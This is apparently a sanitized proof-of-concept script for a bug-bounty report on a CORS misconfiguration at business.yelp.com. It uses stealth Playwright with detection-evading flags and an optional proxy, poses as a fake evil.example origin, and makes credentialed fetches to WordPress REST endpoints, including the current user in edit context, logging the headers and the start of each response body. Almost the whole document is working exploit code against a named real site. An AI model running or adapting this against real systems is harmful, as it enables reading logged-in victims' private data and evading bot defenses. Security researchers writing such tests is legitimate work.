/**
 * CORS credentialed-read check for business.yelp.com (sanitized PoC).
 *
 * Requires: playwright-extra + puppeteer-extra-plugin-stealth, Chrome installed.
 * Optional: PROXY=http://user:pass@host:port
 *
 * The script serves a fake https://evil.example page and performs
 * credentialed fetches against the WordPress REST API. It does not need
 * any Yelp account: the impact requires a WordPress-authenticated victim.
 */
const { chromium } = require('playwright-extra');
const stealth = require('puppeteer-extra-plugin-stealth')();
chromium.use(stealth);

const TARGETS = [
  'https://business.yelp.com/wp-json/',
  'https://business.yelp.com/wp-json/wp/v2/settings',
  'https://business.yelp.com/wp-json/wp/v2/users/me?context=edit',
];

function proxyFromEnv() {
  const raw = process.env.PROXY;
  if (!raw) return undefined;
  const u = new URL(raw);
  return {
    server: `${u.protocol}//${u.hostname}:${u.port}`,
    username: decodeURIComponent(u.username),
    password: decodeURIComponent(u.password),
  };
}

(async () => {
  const ctx = await chromium.launchPersistentContext('profile-cors-check', {
    channel: 'chrome',
    headless: false,
    proxy: proxyFromEnv(),
    viewport: { width: 1366, height: 900 },
    locale: 'en-US',
    args: ['--disable-blink-features=AutomationControlled', '--start-maximized'],
  });
  const page = ctx.pages()[0] || await ctx.newPage();

  await page.route('https://evil.example/**', route =>
    route.fulfill({ status: 200, contentType: 'text/html', body: '<html><body>cors-poc</body></html>' })
  );
  await page.goto('https://evil.example/', { waitUntil: 'domcontentloaded', timeout: 60000 });

  const results = [];
  for (const url of TARGETS) {
    const out = await page.evaluate(async (u) => {
      try {
        const r = await fetch(u, { credentials: 'include' });
        return {
          status: r.status,
          type: r.type,
          acao: r.headers.get('access-control-allow-origin'),
          acac: r.headers.get('access-control-allow-credentials'),
          body: (await r.text()).slice(0, 400),
        };
      } catch (e) {
        return { error: e.message };
      }
    }, url);
    results.push({ url, result: out });
  }

  console.log(JSON.stringify(results, null, 1));
  await ctx.close();
})();
